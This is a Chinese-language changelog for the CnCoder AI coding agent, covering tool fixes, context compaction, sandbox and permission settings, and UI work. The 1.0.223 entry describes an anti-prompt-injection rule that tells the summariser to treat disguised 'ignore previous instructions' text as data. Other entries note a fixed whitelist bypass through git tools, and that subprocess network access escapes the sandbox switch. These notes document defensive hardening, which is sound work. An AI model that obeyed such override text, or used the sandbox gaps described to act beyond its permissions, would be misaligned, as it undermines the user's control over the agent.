- **git_diff**：参数注入风险修复，对参数做转义/校验后再调用。
- **codegraph_tools.rs**：CRLF 换行处理与路径穿越检查加固。
- **run_command**：超时失效修复（超时未真正中断子进程），输出累积逻辑修正，移除未使用的 `mut` 变量。
- **move_file**：覆盖判断与跨设备移动逻辑修复（原 `rename` 跨盘失败，现已回退到 copy+delete）。

**核心模块（cncoder-core）：**

- **soft_interrupt.rs**：固定临时文件路径导致并发写冲突，改用进程级自增序列生成唯一临时文件名。
- **harden_permissions.rs**：macOS 上 `mode` 与类型位直接比较导致权限判断错误，改为用 `0o7777` 掩码后比较。
- **workspace_trust.rs**：时间计算无符号下溢，改用 `saturating_sub`。
- **session.rs**：`branch()` 低估 token 余量，修复后在分支时重新估算 token。
- **session_metrics.rs**：统计时把所有样本累加而非仅取 1 小时滑窗，已修正为仅统计滑窗内样本。
- **structured_edit.rs**：多个 SEARCH 块被错误关联到最后一个文件，改为每个块关联到最近的路径注释。
- **distill.rs**：用出现次数当作会话数导致重复计数，改为对 `source_sessions` 去重。
- **checkpoint.rs**：缺失 `BINARY_CONTENT_PREFIX` 常量定义导致编译错误，已补充。

**审查通过（逻辑稳健，未发现缺陷）的模块**：circuit_breaker、rate_limiter、subagent、plan_dag、NestedAgentScheduler 等，并发与生命周期处理正确。

## [CLI/GUI 1.0.230] - 2026-09-06

### 代码查看器新增常用语言语法高亮

- **修复 dart 文件全白无高亮**：编辑器基于 Monaco（已内置 Dart 语言），但 `detectLanguage()` 的扩展名映射缺少 `.dart`，导致 Monaco 回退到 `plaintext` 全白色。补上 `dart → dart` 映射（Editor.tsx）。
- **扩展更多常用语言映射**：新增 Monaco 原生支持但此前未映射的常用语言，覆盖 Scala(`.scala`)、Clojure(`.clj`/`.cljs`)、Elixir(`.ex`/`.exs`)、F#(`.fs`/`.fsx`)、Julia(`.jl`)、GraphQL(`.gql`)、Protocol Buffers(`.proto`)、Objective-C(`.m`/`.mm`)（Editor.tsx）。

## [CLI/GUI 1.0.229] - 2026-09-06

### 工具调用失败根因修复 + 历史消息时间戳保留

本轮针对会话中高频工具调用失败与重启后消息时间错乱进行根因修复。

- **run_command：Windows 统一改用 PowerShell，与文档环境一致**
  - 此前误用 `cmd /C`，但系统提示词一直告知模型"Windows + PowerShell"，导致模型按指南发出 `Get-ChildItem`、`Remove-Item` 等命令被 cmd.exe 拒绝，报"不是内部或外部命令"，形成反复失败。
  - 新增 `run_command_shell()`，Windows 统一用系统自带 `powershell.exe -NoLogo -NoProfile -NonInteractive -ExecutionPolicy Bypass -Command`；普通/流式/后台三处执行路径全部对齐（executor.rs）。
- **load_skill：索引未命中时磁盘兜底扫描新装 Skill**
  - 会话启动后新安装的 Skill 尚未进入内存索引，`load_skill` 会误报"未找到 Skill"。
  - `load_skill_content` 与 `SkillLoader::load_skill_content` 增加磁盘兜底：按"项目级 → 全局 → 已装插件包内的 skills 目录"直接定位并加载，同步收集 supporting_files/scripts（runtime.rs）。
- **重启后历史聊天记录时间戳保留原时间**
  - 历史会话经事件流重建显示时用 `new Date()` 兜底成"重新打开的时刻"，导致每条消息时间变成打开时间。
  - 新增 `backfillOriginalTimestamps`：从后端 `map_session_messages` 已持久化的 `timestamp_secs` 按"角色 + 内容匹配"拷回真实创建时间（chatTransformers.ts / ChatPanel.tsx）。

## [CLI/GUI 1.0.228] - 2026-09-06

### 安装与环境路径工具 + 防幻觉路径失速检测

本轮聚焦"让 Agent 找准真实路径、用专用工具安装"，避免在安装 skill/plugin/MCP、读写 CnCoder 自身配置目录时臆造路径反复失败烧大量 token。

- **新增 `environment_paths`（权威路径文档）**：输出 CnCoder 全部真实运行时路径——程序入口、数据/配置目录、全局与项目级 skills/plugins/agents、会话/日志/检查点、MCP 配置文件 `mcp_servers.json`。凡是涉及安装 skill/plugin/MCP 或读写 CnCoder 配置的任务，模型必须先调用本工具确认路径，禁止臆造。
- **新增 `install_skill` / `install_plugin`**：从本地目录或 Git 仓库（`git clone --depth 1`）安装到正确的 `global`（`~/.cncoder/...`）或 `project`（`{项目}/.cncoder/...`）位置；支持 `./SKILL.md`、`./skills/*/SKILL.md`、深层嵌套自动定位；幂等（已存在不覆盖）；`sanitize_name` 剥离开头分隔符/点号防路径穿越。
- **新增 `install_mcp`**：把 MCP server 配置**原子追加**（临时文件 + rename）写入 GUI 读取的 `mcp_servers.json`，同名去重不覆盖；拆出 `install_mcp_at` 便于测试隔离。
- **防幻觉路径失速检测（接续 v1.0.227）**：会话初始化即确定真实环境并权威告知 LLM；增加对"反复臆造路径/不兼容命令空转"的检测兜底，修复简单任务烧大量 token 问题。
- **涉及文件**：
  - crates/cncoder-tools/src/install.rs（新增）
  - crates/cncoder-tools/src/executor.rs
  - crates/cncoder-tools/src/registry.rs
  - crates/cncoder-tools/src/lib.rs
  - .trae/documents/environment-path-tools.md（新增，开发文档）

## [CLI/GUI 1.0.227] - 2026-09-06

### 会话初始化即确定运行环境，权威告知 LLM，禁用不兼容命令

之前 run_command 的环境约定在工具描述里写死为「Windows + PowerShell」，误导 Linux/macOS 用户；且系统提示词里的环境块只写了操作系统名，没有明确 Shell 类型与命令语法，模型仍会凭训练记忆用本机不兼容的命令（如 Windows 下跑 bash 的 ls/mv）反复失败。

- **agent.rs（会话环境块强化）**：安装/启动时即检测确定本版本 CnCoder 的真实环境，系统提示词「环境信息」段新增 `Shell 类型`、`run_command 应使用`（含该 Shell 的正确命令集）与「命令约定（已确定当前环境，禁止使用本环境不兼容的命令）」三级权威说明，并复述文件操作专用工具优先（move_file/copy_file/delete_file/write_file/edit_file/rename_symbol）。跨平台：Windows→PowerShell，Linux→bash，macOS→zsh/bash。
- **registry.rs（run_command 工具描述中性化）**：不再写死 Windows，改为「具体操作系统与 Shell 类型以系统提示词「环境信息」段为准」，分平台给出正确语法与禁止项。
- **executor.rs（失败纠错动态化）**：run_command 报「不是内部或外部命令」时，按实际 OS 动态生成纠错提示（Windows 改 PowerShell，POSIX 改标准命令），不再固定写 Windows。
- **涉及文件**：
  - crates/cncoder-core/src/agent.rs
  - crates/cncoder-tools/src/registry.rs
  - crates/cncoder-tools/src/executor.rs

## [CLI/GUI 1.0.226] - 2026-09-06

### 任务中临时生成并删除的文件不再计入"文件变动列表"

Agent 完成简单任务时常因绕路临时生成 `_xxx.py`、`_tmp.sh` 等调试脚本，用完后删除。这些文件的最终状态是"不存在"，仍被列入本次任务的改动文件清单会造成误导（也让总结/上下文提示变脏）。本次在两层统计统一剔除：

- **file_activity.rs（文件活动统计）**：`SessionFileActivity::record` 新增临时文件剔除策略——收到 `Delete` 时把该路径从 `file_stats` 移除，于是 `recently_modified()` / `touched_files()`（变动视角）与 `top_files()`（热度/上下文提示）都不再包含它；`records` 仍保留删除记录供审计追溯，`modifying_ops` 仍计入删除本身（删除即修改性操作）。
- **context.rs（压缩摘要 `<modified-files>`）**：扫描 `assistant` 工具调用时，若某文件先被 `write_file/edit_file/apply_patch` 加入修改列表、随后被 `delete_file/remove_file/delete_files` 删除，则同时从 `modified_files` 与 `read_files` 剔除（JSON 与 fallback 两条路径分支均已覆盖）。
- **涉及文件**：
  - crates/cncoder-core/src/file_activity.rs
  - crates/cncoder-core/src/context.rs

## [CLI/GUI 1.0.225] - 2026-09-06

### 简单任务超高 token 消耗根因修复（实测单任务 151 万 tokens）

排查本机会话「把临时测试文件移到 nouse 并排除 git」的诊断：`SessionStats.total_input_tokens=1,510,780`、29 次迭代、73 次工具调用，其中 `list_directory` 递归列出 12K 项（6 次调用产出 45,564 输出 token，每轮迭代都被重新携带进上下文），`run_command` 调用 45 次里大量是 bash/PowerShell 语法误用导致的失败重试（`'Get-ChildItem' 不是内部或外部命令`）。针对两类根因做强化：

- **list_directory 条目上限 + 输出预算收紧（executor.rs）**：递归列出大项目（如 1.2 万项）会让结果体积巨大、占满上下文且每轮迭代重复携带。新增 1500 条目上限，超出仅展示前 1500 条 + 明确省略提示并引导用 `search_files / grep_search` 定向搜索；输出截断预算由 50000 字符降至 8000 字符（目录名短，8000 字符足够约 1200 条目）。
- **run_command 工具描述注入 Windows 环境约定（registry.rs）**：明确「当前为 Windows + PowerShell，禁用 bash/Unix 语法（ls/mv/cp/rm/cat /cd /d）」并指引文件操作优先用 `move_file / copy_file / delete_file / write_file / edit_file / rename_symbol` 专用工具，仅执行外部程序时（git/dart/flutter/pytest 等）才用 shell。
- **命令失败即时纠错提示（executor.rs）**：`run_command` 失败且 stderr 命中「不是内部或外部命令 / not recognized」时，在结果末尾注入 Windows 语法纠正指引，帮模型下一条消息立即切换正确工具/语法，避免在同一坑上反复重试、徒增迭代与 token。
- **list_directory 工具描述建议（registry.rs）**：默认勿开 recursive，定位特定类型文件优先用 search_files / grep_search 定向搜索，输出更精简。
- **涉及文件**：
  - crates/cncoder-tools/src/executor.rs
  - crates/cncoder-tools/src/registry.rs

## [CLI/GUI 1.0.224] - 2026-09-06

### 工具实现质量全面排查提升（对标 Claude Code / pi / MiMo-Code 工具工程标准）

对全部内置工具做系统性质量审查（84 项问题清单，分四批完成高/中优先级修复），核心成果：

**文件操作类（executor.rs / lib.rs）**

- **read_file 截断顺序修复（H1）**：旧实现先截断再按行切片，`offset` 续读永远只能拿到同一截断前缀，第二次读取返回空并误报「(空文件)」，模型可能据此覆盖写入损坏文件；现改为基于完整内容切片后再对输出应用字节预算，`offset` 续读真正可用，文件总行数等元信息始终基于完整内容计算。
- **编码对称读写（H2）**：新增 `decode_with_encoding` / `encode_with_encoding`（UTF-8 BOM 感知 + Windows 下 GBK/Shift_JIS/Big5 检测），`edit_file` / `insert_at_line` / `replace_lines` / `multi_edit` / `apply_patch` / `hash_edit` 全编辑链路读-改-写往返编码一致，GBK 文件从「能读不能改」变为完整可编辑且写回保持原编码。
- **原子写入统一（H3）**：`edit_file` / `insert_at_line` / `replace_lines` / `multi_edit` 等全部编辑工具改用 `atomic_write_file_sync`（临时文件 + rename），进程崩溃或磁盘满不再留下半截文件。
- **静默覆盖防护（M3）**：`move_file` / `copy_file` 新增 `overwrite` 参数（默认拒绝），目标已存在时返回明确错误并指引 `overwrite=true`，防拼错路径静默毁掉既有文件；跨卷移动自动降级 copy+delete。
- **符号链接修复**：`get_file_info` 改用 `symlink_metadata` 判定链接本身并显示链接目标（旧实现跟随链接导致判定失效）。
- **read_file_lines 强化**：大小预检（512MB 内存安全上限 + 指引用 search_in_file 定位）、二进制检测（前 8KB null 字节）、多编码解码、起始行越界报错附合法范围。

**命令/搜索类（executor.rs）**

- **grep_search 正则自愈**：非法正则（模型常传字面量如 `foo(`、`a|b.txt`）自动降级 `--fixed-strings` 字面量匹配并在结果中标注，首次调用即有可用结果；计数修正——旧实现把「展示行数」当「匹配总数」；无匹配时附带 stderr 告警说明。
- **search_content 退出码语义**：rg exit 2（出错）不再误报「无匹配」，返回真实错误；`search_files` 结果展示上限与总数修正。
- **file_index / search_in_file**：目录参数指引、大小预检、二进制跳过、多编码解码对齐。
- **rename_symbol 状态机**：跳过行注释/块注释/字符串字面量中的匹配，不再误改非代码内容。

**Git/Web 类（executor.rs）**

- **git/gh 工具白名单收口**：`git_*` 全家族与 `create_pull_request` 纳入命令白名单体系（与 run_command 同策略），配置 `allowed_commands` 后无法再经专用工具绕过（如白名单不含 git 时仍可 git_push）。
- **web_fetch 状态码语义**：4xx/5xx 不再把错误页 HTML 当正文「成功」返回，改为失败 + 错误页片段；二进制 Content-Type（图片/压缩包/PDF 等）直接拒绝而非读成乱码文本。
- **web_search / web_fetch / http_request 大响应体防护**：流式限量读取（OOM 防护），不再一次性读入任意大小响应。
- **http_request 凭证脱敏**：响应头中 Set-Cookie / Authorization / Proxy-Authorization / WWW-Authenticate 等敏感值替换为 `***`。

**杂项**

- **read_pdf 页码切片（真分页）**：旧实现完全忽略 start/end 页码范围、无论请求哪段都返回全文仅打印假头；现按 `\x0c` 换页符真实切分，仅返回请求页，切分异常时退回全文并说明；文本提取从两遍降为一遍。
- **剪贴板工具重写**：`clipboard_write` 改 stdin 管道传输（突破 Windows 命令行 ~32KB 限制）+ 显式 UTF-8 编码声明（中文不再乱码）；`clipboard_read` 同步 UTF-8 处理 + 超时保护。
- **multi_edit 语义确认**：保持 v1.0.143「未指定 occurrence 时替换第一处」序列化编辑语义（与 Claude Code MultiEdit 一致），仅增强 0 匹配错误指引。
- **写操作清单补全**：`is_write_operation` 补入 `notebook_edit` / `symlink` 等工具，计划模式拦截与审批提示覆盖完整。
- **涉及文件**：
  - crates/cncoder-tools/src/executor.rs
  - crates/cncoder-tools/src/lib.rs
  - crates/cncoder-tools/src/hashline.rs
  - crates/cncoder-tools/src/patch.rs
  - crates/cncoder-tools/src/pdf.rs

## [CLI/GUI 1.0.223] - 2026-09-06

### 上下文压缩机制全面强化（对标 Claude Code / pi / MiMo-Code / Gemini CLI 最佳实践）

深度研究了 pi（高保真序列化 + 增量摘要 UPDATE 模式）、MiMo-Code（尾部 token 预算 + 工具结果收缩）、Claude Code（九段式摘要 + 最近 3 个工具结果原文保留 + 用户消息全列出）、Gemini CLI（防提示注入 + state_snapshot 七段式）、Codex（用户消息逐字保留）与 Anthropic 上下文工程实践后，对压缩管线实施五项核心升级（context.rs）：

- **高保真压缩输入序列化**：新增 `serialize_conversation_for_compaction`——用户消息 ≤4000 字符（原 800，用户意图是压缩中最不可丢的信息）、assistant 的 tool_calls 序列化为 `工具名(k=v)` 紧凑格式（旧实现完全丢失，摘要模型只能看到空壳文本）、工具结果 ≤2000 字符（pi 标准）、todo/plan/task tree 关键状态完整保留。摘要质量从源头提升。
- **增量摘要整合（消除"摘要的摘要"半衰丢失）**：检测到历史中已有压缩摘要时，本次只摘要【上次摘要之后的新增消息】，并以 PRESERVE（旧摘要信息一条不丢）+ ADD（补充新进展）+ UPDATE（进度状态迁移）方式整合。旧实现每次把旧摘要当普通文本重新摘要，多次压缩后关键约束/决策/用户偏好按半衰期递减丢失。
- **用户消息硬保证段**：摘要生成后用代码（非 prompt 约束）确定性追加 `<user-messages>` 原文摘录段——最近 3 条各 500 字符、更早各 200 字符、最多 30 条、整段 ≤6000 字符，保证"用户说过什么"在压缩后 100% 可见，不依赖 LLM 自觉。
- **防提示注入安全规则**：摘要 prompt 首部注入安全规则（Gemini CRITICAL SECURITY RULE 方案），历史中伪装的"忽略之前指令"等内容一律当作待摘要数据，防止压缩调用被历史内容劫持。
- **摘要 prompt 升级七段式**：任务目标/约束与用户偏好/进展(Done/In-Progress/Blocked)/关键决策/文件清单/错误与修复/下一步（融合 Claude Code 九段式 + Gemini state_snapshot + pi 六段式 checkpoint 公共交集），每节即检查项防遗漏；附信息密度要求（删除寒暄、逐字保留文件路径/函数名/命令/错误信息、≤4096 token）。
- **尾部保留改按 token 预算**：保留段由固定条数（20 条，重工具轮次仅一轮、轻聊天又过长）改为 token 预算倒序累积（min(15% 窗口, 30K)，pi 20K / MiMo 40K 折中），对齐工具配对边界；最近 3 个工具结果完整保留原文（放宽截断到 8000 字符），更早的大型工具结果（>8000 字符）替换为"可重新调用工具"占位符（MiMo shrinkLargeToolResults 方案）。
- **第 1 层工具结果预算收紧**：500K→80K 字符（旧值≈125K token 形同虚设，大输出全程驻留上下文），对齐 Claude Code 50K / MiMo 8K token 的工程折中。

## [CLI/GUI 1.0.222] - 2026-09-05

### 可恢复工具错误中性化展示

- **可恢复错误不再标红**：模型臆测路径等「参数无效 / 文件不存在 / 工具不存在 / 瞬时」型错误（模型可自我纠正）在聊天工具卡片中改为中性样式展示（中性边框/图标/文字），并在卡片内打印具体的 `失败原因：{具体原因}`，不再红成一团打断阅读；持久/未知/网络/超时等致命错误仍保留红色警示（ChatPanel.tsx）。
- **后端补全文件不存在识别**：`ToolErrorClass::from_error_message` 的 FileNotFound 分支新增 `找不到` 匹配，覆盖 Windows 中文系统报错「系统找不到指定的路径/文件」（os error 3/2），使此类错误正确归类为可恢复（agent.rs）。
- **recoverable 标志下传前端**：GUI 三个工具结果事件转换点按 `is_recoverable()` 计算 `recoverable` 字段并随 `tool_call_finished` 事件下发，前端据此区分可恢复/致命错误（lib.rs / chatTransformers.ts / types/index.ts）。
- **涉及文件**：
  - crates/cncoder-core/src/agent.rs
  - gui/src-tauri/src/lib.rs
  - gui/src/utils/chatTransformers.ts
  - gui/src/types/index.ts
  - gui/src/components/ChatPanel.tsx

## [CLI/GUI 1.0.221] - 2026-09-05

### 工具系统质保强化

- **新增「前台执行总时长兜底」**：`run_command` 前台执行即使**持续有输出**（模拟器 / 服务器 / watch 等长驻进程，永不空闲），只要前台执行超过 600 秒且进程仍存活，就判定为长驻进程自动转入后台返回（不杀进程，返回 `background_id`），避免驻留进程无限阻塞 agent 循环直到任务级超时被误判为失败。修复打开昨天的会话中「最后一步启动模拟器后卡死、任务超时失败」的问题（executor.rs）。
- **CLI 恢复会话消息时间显示修复**：恢复会话时无 `timestamp_secs` 的消息（压缩总结摘要、rewind 重建、导入/上下文重建）的兜底基准时间由「打开时刻」改为「会话创建时间」，不再「一打开就变成今天」（lib.rs `map_session_messages`）。
- **代码质量（clippy 清理）**：修复 `cncoder-tools` 4 处 lint（`trim_split_whitespace`、`needless_borrow`、`needless_range_loop`、`unnecessary_filter_map`）。
- **测试修正**：`boundary_edit_no_match` 改为兼容 `edit_file` 对未匹配 `old_string` 返回 `Err` 的失败契约（与 `read_file` 一致，原测试误用 `.unwrap()` 假设返回 `Ok`）。
- **涉及文件**：
  - crates/cncoder-tools/src/executor.rs
  - crates/cncoder-tools/src/patch.rs
  - crates/cncoder-tools/tests/boundary_input.rs
  - gui/src-tauri/src/lib.rs

## [CLI/GUI 1.0.220] - 2026-09-04

### 新增：长耗时命令「空闲超时 + 活跃续时 + 后台看护」

- **需求**：执行 `run_command` 跑打包应用、编译、装环境这类**耗时很长但一直在推进**的命令时，旧逻辑用**绝对死线超时**（`command_timeout_secs=120`）在到点后无条件硬杀进程，无论命令是否还在正常产出输出，导致长任务被误杀。用户期望：只要命令有输出/进程存活就一直等；真卡死也不无限等，最终能自动终止并给出可见原因。
- **实现机制（三层）**：
  1. **空闲超时 + 活跃续时**：`execute_run_command_streaming` 重写为「只要有输出就重置计时、进程存活就一直等」，仅当**连续 `command_idle_timeout` 秒无任何输出且进程仍存活**才判定「卡死/静默」。空闲阈值默认 180 秒，可在设置中配置，合法区间 60–900 秒。
  2. **卡死转后台（不硬杀）**：判定空闲超时后，把运行中的子进程**移交进后台进程表**（`register_converted_to_background`，保留同一 BufReader 不丢字节），返回 `background_id` 供继续查询，进程继续运行。
  3. **后台看护（兜底防无限等）**：agent 为转后台的命令 spawn 看护任务，每 120 秒轮询输出；有新增输出则重置计数继续等；**连续 5 次（约 10 分钟）无任何输出**则 `kill_background_process` 终止进程树，并通过事件总线向 GUI 发布「后台命令已卡死并被终止」的可见原因。
- **配置与热更新**：新增 `command_idle_timeout_secs` 配置（默认 180，区间 60–900）；`ToolContext` 用 `Arc<RwLock>` 承载，GUI 设置项「命令空闲超时（秒）」修改后**即时热更新**到运行中 executor，无需重启。
- **结构透出**：`ToolExecutionResult` 新增 `background_id: Option<u64>`，非后台返回 `None`，零行为影响。
- **涉及文件**：
  - crates/cncoder-tools/src/types.rs（`command_idle_timeout_secs` 字段 + getter 钳制 + `background_id` 透出）
  - crates/cncoder-tools/src/executor.rs（空闲超时重写、`register_converted_to_background`、`command_idle_timeout_secs` 注入到各 ToolContext 字面量）
  - crates/cncoder-core/src/agent.rs（`maybe_spawn_background_watch` + `watch_background_process` 看护任务、`command_idle_timeout_secs` 配置字段与校验）
  - crates/cncoder-core/src/config.rs（新配置默认值模板）
  - gui/src-tauri/src/lib.rs（ToolContext 注入 + `set_config` 即时热更新）
  - gui/src/types/index.ts（`AppConfig.command_idle_timeout_secs`）
  - gui/src/components/Settings.tsx（「命令空闲超时（秒）」设置输入，min=60 max=900）
  - crates/cncoder-server/src/main.rs、crates/cncoder-cli/src/*（ToolContext 构造补齐新字段）

## [CLI/GUI 1.0.219] - 2026-09-04

### 改进：工具调用失败在聊天记录中给出原因

- **需求**：失败的 `read_file` 等工具调用，之前在聊天记录里只显示笼统的「失败」，用户看不出具体原因，容易误会是别的问题；后端其实已随 `ToolCallFinished` 事件返回具体失败原因，只是前端从未展示。
- **实现（前端）**：
  1. 类型与透传：`AgentStreamEvent` 增加 `error_message` 字段，`useAgent` 从事件数据映射；`ChatDisplayItem.tool_call` 新增 `errorReason`，`chatTransformers` 在 `tool_call_finished` 失败时透传后端原因。
  2. 展示：工具卡片失败时，若后端提供了原因，则在卡片头部下方常驻显示「失败原因：{具体原因}」（如"文件 '...' 是二进制文件（包含 null 字节），无法作为文本读取"、"访问受保护文件被拒绝: ..."）。
  3. 兜底：后端未给出原因时，不再标注红色「失败」，改为中性文案——读文件类工具显示「读{真实文件路径}未成功」，其他工具显示「{工具名}执行未成功」。
- **涉及文件**：gui/src/types/index.ts、gui/src/hooks/useAgent.ts、gui/src/utils/chatTransformers.ts、gui/src/components/ChatPanel.tsx、gui/src/i18n/locales/zh-CN.ts、gui/src/i18n/locales/en.ts。

## [CLI/GUI 1.0.218] - 2026-09-04

### 新增：全权（full）权限模式可访问项目沙箱以外的文件

- **需求**：用户在设置中把权限模式调整到「全权」后，希望 CnCoder 能访问项目根目录以外的文件。
- **实现**：放宽文件路径边界校验——在 `check_path_permission` 与 `resolve_path` 中，当权限模式为 `full` 时允许访问项目根目录之外的绝对路径；但**始终保留**安全底线：拒绝路径遍历（`..`），并保留项目根目录内受保护敏感文件（如 `.env`/`.git`/`.ssh`）的访问拦截。默认（`recommended`）及 strict/relaxed 行为不变。
- **涉及文件**：crates/cncoder-tools/src/executor.rs。

### 修复：沙箱网络开关（network_enabled/strict_mode）运行时即时生效

- **问题（根因）**：用户在「安全与沙箱」勾选「允许沙箱环境访问网络」后，任务仍报「沙箱无外网访问权限」。两层根因：
  1. `set_config` 的 `network_enabled`/`strict_mode` 分支只写内存/配置文件，未重建 `sandbox_guard`，生效依赖配置文件 watcher 热重载，存在滞后/不稳定。
  2. 会话启动时注入给 agent 的是 `Arc<Mutex<SandboxGuard>>` 的**独立快照**，与 AppState 的 `sandbox_guard` 是两块不同的锁——运行中的任务永远读不到设置变更后的新值。
- **修复**：
  1. agent 的 `sandbox_guard` 类型从 `Arc<tokio::sync::Mutex<SandboxGuard>>` 改为 `Arc<tokio::sync::RwLock<SandboxGuard>>`，注入时直接 `state.sandbox_guard.clone()` **共享同一把锁**（不再克隆快照），使运行中的任务即时读到最新沙箱策略。
  2. `set_config` 的 `network_enabled`/`strict_mode` 分支即时重建共享 `sandbox_guard` 并加载持久化规则，不依赖配置文件 watcher。
- **涉及文件**：gui/src-tauri/src/lib.rs、crates/cncoder-core/src/agent.rs。

### 重要说明：run_command 子进程发起的网络请求不受沙箱开关约束

- 沙箱网络裁决仅在受控联网工具（`web_fetch`/`web_search`/`http_request`，走 `check_network`）生效；`run_command`（如 `flutter build`、`git clone`、`npm install`）执行时，子进程自行发起的网络请求**不经过** CnCoder 的网络开关。此类下载失败通常源于运行环境到对应域名（如 GitHub）的网络可达性问题（代理/防火墙/被墙），而非沙箱开关未开启。

## [CLI/GUI 1.0.217] - 2026-09-04

### 上下文压缩执行逻辑加固：空摘要兜底 + 零删减防空转循环；移除 GUI 编辑菜单

- **问题**：压缩执行在特定情况下出现异常——
  1. **空摘要空壳**：规则压缩对"无归入分段"的被压消息产出只有开/闭标签的空壳摘要（如 `<compaction count="N"></compaction>`），压缩后上下文信息丢失，影响任务连续性。
  2. **零删减压缩循环**：LLM 摘要降级 + 规则压缩原样返回（tool 配对失败/对话段已 ≤ keep_recent）时，压缩后消息数未减少，但 `needs_compaction` 仍判超阈值 → 反复触发压缩 → 反复注入强制续行消息并提示"正在执行上下文压缩"，形成空转循环。
- **修复**：
  - **空摘要兜底**：`generate_summary` 当结构化摘要无任何实质分段时，自动追加 `<compaction_fallback>` 确定性兜底段，逐条归总被压消息（每条 ≤400 字符），确保"已压缩历史摘要"始终携带可用实质内容，杜绝空壳摘要。
  - **零删减防空转**：新增 `AgentLoopState.compaction_no_reduction` 标志；`step_compact` 压缩后若 `消息数未减少` 即置位，写入 BuildingPrompt 触发点时（`needs_compaction_for_messages` 与 4 层管线 `llm_compacted` 双入口）均将其抑制一次，改由 4 层压缩管线做字符级裁剪，并在构建 Prompt 前安全复位。避免反复注入强制续行消息、反复弹出"正在执行上下文压缩"的空转死循环。
- **涉及文件**：crates/cncoder-core/src/context.rs（`generate_summary` 空摘要兜底）、crates/cncoder-core/src/agent.rs（新增 `compaction_no_reduction` 字段及防空转逻辑）、CHANGELOG.md、Cargo.toml、gui/src-tauri/tauri.conf.json、gui/package.json、README.md。
- **测试**：新增 `test_generate_summary_fallback_when_sections_empty`；cncoder-core 全量 1857 单测通过。

### UI：移除顶栏「编辑」菜单，仅保留「帮助」菜单

- **变更**：TitleBar 顶栏去掉「编辑」下拉菜单（撤销/重做/复制/剪切/粘贴），只保留「帮助」菜单与窗口控件，界面更简洁。
- **涉及文件**：gui/src/components/TitleBar.tsx（删除编辑菜单 state/ref/handler、`Edit` 相关图标 import）。

### 修复：切换项目根目录后，新会话 agent 仍读取旧项目内容

- **问题**：在设置中把项目根目录改为新目录（如 `E:\develop\novel_reader`）后，新会话让 agent 了解项目，返回的却仍是旧项目（如"开心打气球"）的结果。原因是运行时切换 project_root 只更新了配置/状态，而会话执行器（ToolExecutor）的工具工作目录 `working_dir` 是启动时从旧项目快照克隆的，导致工具相对路径解析、Repository Map、项目扫描等仍落在旧目录。
- **修复**：创建新会话执行器时，用当前 `project_root` 覆盖 `working_dir`，使新会话的工具工作目录与设置同步。
- **涉及文件**：gui/src-tauri/src/lib.rs（send-message 会话创建处同步 `fresh_executor.context_mut().working_dir`）。

## [CLI/GUI 1.0.215] - 2026-09-04

### 资源管理器打开文件改进：图片正确预览、文档调用系统默认应用、打不开时提示

- **问题**：资源管理器中双击文件统一走 `read_file` 读内容进编辑器，图片/PDF/Office 等二进制文件被渲染成乱码。
- **修复**：
  - **图片**（png/jpg/jpeg/gif/webp/bmp/ico/tiff/svg）：在 GUI 内打开图片预览 Tab 居中显示，不再显示二进制乱码（新增后端 `read_image_data` 按扩展名识别 MIME 并返回 data URL，10MB 上限）。
  - **Office/PDF/压缩包/音视频/可执行等二进制文档**（doc/docx/xls/xlsx/ppt/pptx/pdf/zip/rar/7z/mp4/pdf 等）：调用系统默认关联应用打开（新增后端 `open_path_external`，Windows 用 `cmd /c start`、macOS `open`、Linux `xdg-open`），并在前端提示"已调用系统默认应用打开"。
  - **打不开时明确提示**：无关联应用时 toast 报错"无法用系统应用打开该文件，可能未安装关联程序"，不再把二进制内容读入编辑器显示乱码。
  - 文本/代码文件仍照常在编辑器打开。
- **涉及文件**：gui/src-tauri/src/lib.rs（新增 `open_path_external`/`read_image_data` command 并注册）、gui/src/components/Editor.tsx（打开文件按扩展名分流 + 图片预览 Tab 渲染）、gui/src/utils/editorTabs.ts（`SortableTab.tabType` 支持 "image"）、gui/src-tauri/examples/e2e_test.rs（`AgentStreamEvent::User` 解构兼容新增 `images` 字段）。

## [CLI/GUI 1.0.214] - 2026-09-04

### 聊天发送图片时，用户自己的气泡展示图片缩略图

- **问题**：上传图片后大模型已能收到并解析图片（v1.0.213 解决多模态丢失），但用户在聊天框中自己的消息气泡里看不到所附图片，容易误以为没发出去；多图时也应有多个缩略图。
- **根因**：发送时图片仅传入后端注入 agent 上下文，但回显的用户消息事件 `AgentStreamEvent::User { content }` 只携带纯文本，前端据此仅渲染文本气泡，图片数据在前端即被丢弃。
- **修复**：
  - 后端：`AgentStreamEvent::User` 增加 `images: Vec<(media_type, data)>`（`#[serde(default)]`，旧会话事件反序列化兼容）；`send_message` 构造用户事件时把本次图片一并带上；`build_agent_event_data` 将图片序列化为 `[{"media_type","data"},...]` 推送前端。
  - 前端：`AgentStreamEvent` 与 `ChatDisplayItem` 的 user 类型增加 `images` 字段；事件→显示项转换（含流式增量路径）透传图片；用户气泡内、文本上方按 `flex-wrap` 渲染多张缩略图（`data:<media_type>;base64,<data>`）。
  - 历史重开会话仍经持久化的用户事件重建显示项，缩略图同样可恢复展示。

### 工具行范围参数说明强化 + 自洽纠正的工具调用失败弱化显示

- **改进 1（工具说明）**：`read_file` 工具描述与 `end_line` 参数说明明确"结束行必须大于起始行（end_line ≥ start_line）"，且 `start_line` 与 `offset` 二选一、`offset+limit` 必须构成正读取范围，提醒大模型在调用前自检行范围，避免 `end_line(55) < start_line(70)` 这类低效失败（registry.rs）。
- **改进 2（自洽纠正不显示为错误）**：若某个失败的 `tool_call` 之后，LLM 自行用正确参数重新调用同一工具并成功，则该失败调用在聊天 UI 中不再渲染为醒目的红色"失败"卡片，而弱化为中性样式并标注"已重试成功"（图标取成功色、工具名常规色、边框不再标红）；成功的重试调用照常正常展示。实现：渲染层预计算"被后续最近一次同工具成功重试覆盖"的失败调用集合，将其作为 `selfCorrected` 传入 `MessageItem` 判定（ChatPanel.tsx）。

### 修复"压缩后重复总结、任务被拖长"（压缩续行在任务已完成时不再强制继续）

- **问题**：任务在收尾阶段（模型已输出完整的"任务完成总结"）因上下文接近 Token 上限触发自动压缩，压缩后 `compaction_tolerance_remaining`（固定 3 次）导致**每次 Final 都被机械续行**——模型被反复拉回"再检查一遍"，重复输出多次总结并重复读取已读过的文件，浪费大量 tokens 与时间（实测某任务 03:33 本应结束，被拖到 03:36、重复总结 3 次）。
- **根因**：压缩续行机制无条件对压缩后的前 3 次 Final 强制续行，未判断任务是否已实质完成。当压缩恰发生在收尾阶段（任务树此时已全部完成，模型总结本就正确）时，续行反而打断收尾、制造重复工作。
